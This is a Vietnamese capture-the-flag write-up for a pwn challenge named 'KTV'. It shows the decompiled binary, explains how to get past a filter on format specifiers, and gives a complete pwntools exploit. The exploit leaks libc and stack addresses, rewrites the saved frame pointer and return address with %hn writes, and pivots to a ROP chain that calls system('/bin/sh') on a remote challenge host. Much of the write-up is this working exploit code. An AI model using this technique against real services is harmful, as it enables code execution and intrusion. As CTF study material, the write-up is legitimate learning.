# KTV
## Source code
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v4; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v5; // [rsp+8h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  init(argc, argv, envp);
  while ( 1 )
  {
    puts("Welcome to KTV");
    menu();
    __isoc23_scanf("%d", &v4);
    while ( getchar() != 10 )
      ;
    if ( v4 == 3 )
      break;
    if ( v4 <= 3 )
    {
      if ( v4 == 1 )
      {
        shoutout();
      }
      else if ( v4 == 2 )
      {
        sing();
      }
    }
  }
  return 0;
}
unsigned __int64 shoutout()
{
  char buf[104]; // [rsp+0h] [rbp-70h] BYREF
  unsigned __int64 v2; // [rsp+68h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  printf("Enter your name: ");
  read(0, buf, 100u);
  printf("Shoutout to: %s\n", buf);
  return v2 - __readfsqword(0x28u);
}
unsigned __int64 sing()
{
  int v1; // [rsp+0h] [rbp-110h]
  char src[11]; // [rsp+5h] [rbp-10Bh] BYREF
  char buf[112]; // [rsp+10h] [rbp-100h] BYREF
  char dest[10]; // [rsp+80h] [rbp-90h] BYREF
  _BYTE v5[6]; // [rsp+8Ah] [rbp-86h] BYREF
  unsigned __int64 v6; // [rsp+108h] [rbp-8h]

  v6 = __readfsqword(0x28u);
  strcpy(src, "You sang: ");
  while ( 1 )
  {
    printf("Please type your song lyrics: ");
    v1 = read(0, buf, 100u);
    memcpy(dest, src, sizeof(dest));
    memcpy(v5, buf, v1);
    buf[strcspn(buf, "\r\n")] = 0;
    if ( !strchr(buf, '%') && !(unsigned int)has_format_conversion((__int64)dest) )
      break;
    puts("Invalid lyrics: format specifiers are not allowed. Please try again");
  }
  printf(dest);
  return v6 - __readfsqword(0x28u);
}
__int64 __fastcall has_format_conversion(__int64 a1)
{
  __int64 i; // [rsp+10h] [rbp-8h]

  for ( i = 0; *(_BYTE *)(a1 + i); ++i )
  {
    if ( *(_BYTE *)(a1 + i) == '%' )
    {
      ++i;
      while ( *(_BYTE *)(a1 + i) == '-'
           || *(_BYTE *)(a1 + i) == '+'
           || *(_BYTE *)(a1 + i) == ' '
           || *(_BYTE *)(a1 + i) == '#'
           || *(_BYTE *)(a1 + i) == '0' )
        ++i;
      while ( *(char *)(a1 + i) > '/' && *(char *)(a1 + i) <= '9' )
        ++i;
      if ( *(_BYTE *)(a1 + i) == '$' )
        ++i;
      if ( *(_BYTE *)(a1 + i) == '.' )
      {
        ++i;
        while ( *(char *)(a1 + i) > '/' && *(char *)(a1 + i) <= '9' )
          ++i;
      }
      while ( *(_BYTE *)(a1 + i) == 'h'
           || *(_BYTE *)(a1 + i) == 'l'
           || *(_BYTE *)(a1 + i) == 'j'
           || *(_BYTE *)(a1 + i) == 'z'
           || *(_BYTE *)(a1 + i) == 't'
           || *(_BYTE *)(a1 + i) == 'L' )
        ++i;
      if ( *(_BYTE *)(a1 + i) == 'p'
        || *(_BYTE *)(a1 + i) == 'x'
        || *(_BYTE *)(a1 + i) == 's'
        || *(_BYTE *)(a1 + i) == 'X' )
      {
        return 1;
      }
    }
  }
  return 0;
}

```
Ngoài trừ hàm `has_format_conversion` thì còn lại code khá dễ đọc. Tuy nhiên cũng có vài hàm khá lạ như `strcspn(buf, "\r\n")` hay `strchr(buf, '%')`. 
- Qua tìm hiểu em cũng biết được `strcspn()` sẽ giúp mình tính độ dài của chuỗi kí tự không chứa kí tự cấm. Ví dụ chuỗi `aaa\n` và bài cấm \n thì nó sẽ trả về 3
- `strchr(buf, '%')` sẽ giúp mình tìm kí tự được yêu cầu và nếu tìm thấy thì sẽ trả về địa chỉ của kí tự đó luôn còn nếu không có thì sẽ trả về null
## Bug 
Bug của bài khá dài khi ngay trong hàm sing có format string

<img width="325" height="35" alt="image" src="https://github.com/user-attachments/assets/29213409-e859-466e-a2b2-b12b6924d5ee" />


Tuy nhiên author lại không để ta dễ dàng khai thác nó khi cho khá nhiều filter gồm check dấu % và nếu mà dùng %p %s %x %X là nó cho ta nhập lại chứ không out ra để format string
- Giờ ta buộc phải tìm cách để leak, nếu debug và chạy thử thì sẽ thấy tại hàm sing khi ta nhập vào buf và printf thì nó sẽ in mấy cái mình nhập vào buf ra luôn và ngay bên dưới còn có địa chỉ libc cũng như stack nữa => Chỉ cần nhập đủ số byte là có thể leak được libc và stack rồi

<img width="524" height="79" alt="image" src="https://github.com/user-attachments/assets/67db4469-bc2a-48b8-8f88-7e8aec5b0b03" />


<img width="503" height="29" alt="image" src="https://github.com/user-attachments/assets/87f0e971-3674-46b1-9d8f-abd7dbeff76b" />


Leak xong rồi thì giờ mình chỉ cần nhập ropchain và set up để format string sao cho thay đổi cái saved rip thành leave ret và cái saved rbp thành pop rdi -8 để sau khi leave ret thì nó sẽ thực thi ropchain của mình 
- Quá trình này cũng khá là cực vì phải debug và thay đổi offset liên tục sao cho chuẩn và tính toán saved rip cũng như tính target (nơi chứa ropchain)
  
<img width="1295" height="592" alt="image" src="https://github.com/user-attachments/assets/224d16c1-f08a-499e-9806-1b48219d9fff" />


## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./KTV_patched_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False) 
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('62.171.183.36',30015)
else:
    p = process(exe.path)
# GDB()
# input()
###           Leak libc           ###
sla(b'Enter your choice: ',b'2')
sa(b'Please type your song lyrics: ',b'a'*38)
ru(b'a'*38)
libc_leak=u64(r(6)+b'\0'*2)
print('libc leak:',hex(libc_leak))
libc.address=libc_leak-0x213580
print('libc base:',hex(libc.address))
poprdi=libc.address+0x000000000011b9ba
binsh=next(libc.search(b'/bin/sh'))
ret=0x0000000000401758
system=libc.sym['system']
payload=p64(poprdi)+p64(binsh)+p64(ret)+p64(system)
###           Leak stack           ###
sla(b'Enter your choice: ',b'2')
sa(b'Please type your song lyrics: ',b'a'*6)
ru(b'a'*6)
stack_leak=u64(r(6)+b'\0'*2)
print('stack leak:',hex(stack_leak))
###           Get shell           ###
savedrip=stack_leak+88
target=stack_leak-8-8
print('target:',hex(target))
byte=target&0xffff
print('byte:',hex(byte))
print('saved rip:',hex(savedrip))
sla(b'Enter your choice: ',b'2')
sa(b'Please type your song lyrics: ',b'a'*5+b'\n'+(f'%{0x47}c%27$hhn'.encode()+f'%{byte-0x57}c%28$hn'.encode()).ljust(24,b'a')+p64(savedrip)+p64(savedrip-8)+payload)

ia()
```
## Kinh nghiệm và bài học rút ra
Bài giúp em biết được thêm công dụng của vài hàm mới cũng như nâng cao khả năng debug tính toán cũng như nhìn nhận vấn đề vì phải debug nhiều lần và quan sát cũng như tính toán offset để nó giống ý mình
